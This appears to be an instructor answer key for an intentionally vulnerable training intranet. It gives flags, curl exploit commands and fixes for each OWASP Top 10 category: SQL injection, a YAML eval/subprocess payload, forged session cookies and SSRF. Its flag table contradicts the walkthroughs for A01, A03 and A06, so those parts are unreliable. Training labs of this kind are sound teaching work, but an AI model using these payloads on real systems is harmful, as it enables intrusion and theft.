# Corptal Intranet — Instructor Solution Guide

> ⚠️ **Canonical, always-current walkthrough is the in-app guide:** `…/labs/guide/lab3`
> (bilingual, step-by-step). The flag table below is current, but for **A01** (now *mass
> assignment*, not IDOR), **A03** (now *OS command injection*, not SQLi) and **A06** (now
> *jsonpickle deserialization*, not YAML) walkthroughs, use the in-app guide.

**Confidential — answer key.** Commands assume `URL=http://localhost:8003`.

```bash
URL=http://localhost:8003
```

| # | Category | Flag |
|---|----------|------|
| A01 | Broken Access Control (mass assignment) | `FLAG{corp_a01_mass_assignment_role}` |
| A02 | Cryptographic Failures | `FLAG{corp_a02_reversible_password_vault}` |
| A03 | Injection (OS command injection) | `FLAG{corp_a03_command_injection}` |
| A04 | Insecure Design | `FLAG{corp_a04_expense_self_approval}` |
| A05 | Security Misconfiguration | `FLAG{corp_a05_git_config_exposed}` |
| A06 | Vulnerable & Outdated Components (jsonpickle) | `FLAG{corp_a06_jsonpickle_rce}` |
| A07 | Identification & Auth Failures | `FLAG{corp_a07_remember_cookie_forged}` |
| A08 | Software & Data Integrity Failures | `FLAG{corp_a08_forged_session_cookie_admin}` |
| A09 | Logging & Monitoring Failures | `FLAG{corp_a09_no_audit_trail}` |
| A10 | SSRF | `FLAG{corp_a10_ssrf_internal_hr}` |

> **Dependency chain:** A05 (leak `SECRET_KEY`) → A08 (forge admin session) → A06 & A09 (admin-only).
> A03 → A02. A01, A04, A07, A10 are independent (any employee login).

Helper — log in as an employee:
```bash
curl -s -c jar -d "username=jdoe&password=Summer2024" "$URL/login" -o /dev/null
```

---

## A01 — Broken Access Control (IDOR)
`GET /payslip/<id>` doesn't verify ownership. The CEO's payslip is `503`:
```bash
curl -s -b jar "$URL/payslip/503" | grep -o "FLAG{[^}]*}"
```
**Flag:** `FLAG{corp_a01_idor_payslip_leak}` · **Fix:** authorize each record against the session user.

---

## A02 — Cryptographic Failures
The employee "SSO password vault" (`password_enc`) is base64, not encryption. Dump it via A03,
then decode the `svc_backup` account:
```bash
echo 'RkxBR3tjb3JwX2EwMl9yZXZlcnNpYmxlX3Bhc3N3b3JkX3ZhdWx0fQ==' | base64 -d
```
**Flag:** `FLAG{corp_a02_reversible_password_vault}` · **Fix:** never store recoverable passwords;
use argon2/bcrypt; if reversible secrets are truly needed, use a real KMS + AES-GCM.

---

## A03 — SQL Injection
`GET /directory?q=` concatenates input; 3 columns (`username, full_name, title`):
```bash
curl -s "$URL/directory?q=x'%20UNION%20SELECT%20k,v,''%20FROM%20app_config--%20-"
```
Leaks `flask_secret = corptal-intranet-prod-secret` and the flag.
**Flag:** `FLAG{corp_a03_sqli_employee_directory}` · **Fix:** parameterized queries.

---

## A04 — Insecure Design (self-approval)
`/expenses/approve/<id>` enforces no segregation of duties: the submitter can approve their
own large claim.
```bash
# submit a $50,000 claim as jdoe, then approve it yourself
curl -s -b jar -d "amount=50000&description=self+deal" "$URL/expenses" -o /dev/null
ID=$(curl -s -b jar "$URL/expenses" | grep -oE 'approve/[0-9]+' | head -1 | cut -d/ -f2)
curl -s -b jar "$URL/expenses/approve/$ID" | grep -o "FLAG{[^}]*}"
```
**Flag:** `FLAG{corp_a04_expense_self_approval}` · **Fix:** enforce maker/checker (approver ≠
submitter), require manager role, and add approval thresholds — a design control, not a filter.

---

## A05 — Security Misconfiguration
The `.git` directory and `.env` were deployed to the web root:
```bash
curl -s "$URL/robots.txt"
curl -s "$URL/.git/config"   # remote URL w/ embedded token + FLAG
curl -s "$URL/.env"          # SECRET_KEY=corptal-intranet-prod-secret  (feeds A08)
```
**Flag:** `FLAG{corp_a05_git_config_exposed}` · **Fix:** never deploy `.git`/`.env` to web root;
deny dotfiles at the web server; rotate any exposed secret/token.

---

## A06 — Vulnerable & Outdated Components (YAML RCE) — *admin only (A08 first)*
`POST /admin/import` uses `yaml.load(..., Loader=yaml.Loader)` on an outdated PyYAML:
```bash
# COOKIE = forged admin session from A08
curl -s -b "session=$COOKIE" "$URL/admin/import" \
  --data-urlencode "data=!!python/object/apply:builtins.eval [\"open('secret_a06.txt').read()\"]" \
  | grep -o "FLAG{[^}]*}"
```
`!!python/object/apply:subprocess.check_output [[["id"]]]` proves full command execution.
**Flag:** `FLAG{corp_a06_yaml_import_rce}` · **Fix:** `yaml.safe_load`; patch dependencies; SCA in CI.

---

## A07 — Identification & Authentication Failures (forge remember cookie)
The `remember` cookie is `base64(username)` with no signature. Forge it to impersonate the CEO:
```bash
curl -s -b "remember=$(printf ceo | base64)" "$URL/profile" | grep -o "FLAG{[^}]*}"
```
**Flag:** `FLAG{corp_a07_remember_cookie_forged}` · **Fix:** identity tokens must be signed/opaque
and server-validated; bind to a server-side session; never trust client-supplied identity.

---

## A08 — Software & Data Integrity Failures (forge signed session)
The Flask session cookie is signed — but `SECRET_KEY` leaked in A05. Re-sign a session with
`role=admin`:
```bash
pip install flask-unsign
COOKIE=$(flask-unsign --sign --cookie "{'username':'attacker','role':'admin'}" \
         --secret 'corptal-intranet-prod-secret')
curl -s -b "session=$COOKIE" "$URL/admin" | grep -o "FLAG{[^}]*}"
```
**Flag:** `FLAG{corp_a08_forged_session_cookie_admin}` · **Fix:** keep `SECRET_KEY` secret and
rotate on exposure; store roles server-side, not in client-trusted claims; consider signed +
encrypted server-side sessions.

---

## A09 — Security Logging & Monitoring Failures
With the admin session, read the audit log:
```bash
curl -s -b "session=$COOKIE" "$URL/admin/audit" | grep -o "FLAG{[^}]*}"
```
Your IDOR, SQLi, self-approval, and privilege forgery appear nowhere.
**Flag:** `FLAG{corp_a09_no_audit_trail}` · **Fix:** log auth, access-control denials, privilege
use and record access; centralize + alert; test detection.

---

## A10 — SSRF
`POST /import-photo` fetches any URL server-side:
```bash
curl -s -b jar --data-urlencode "url=http://127.0.0.1:8003/internal/hr" \
  "$URL/import-photo" | grep -o "FLAG{[^}]*}"
```
**Flag:** `FLAG{corp_a10_ssrf_internal_hr}` · **Fix:** allow-list destinations; validate resolved
IP (block loopback/RFC1918/metadata); disable redirects; isolate egress (hardened compose uses an
`internal` network).

---

## Reset
```bash
curl -s "$URL/instructor/reset?key=reset-corptal"
```
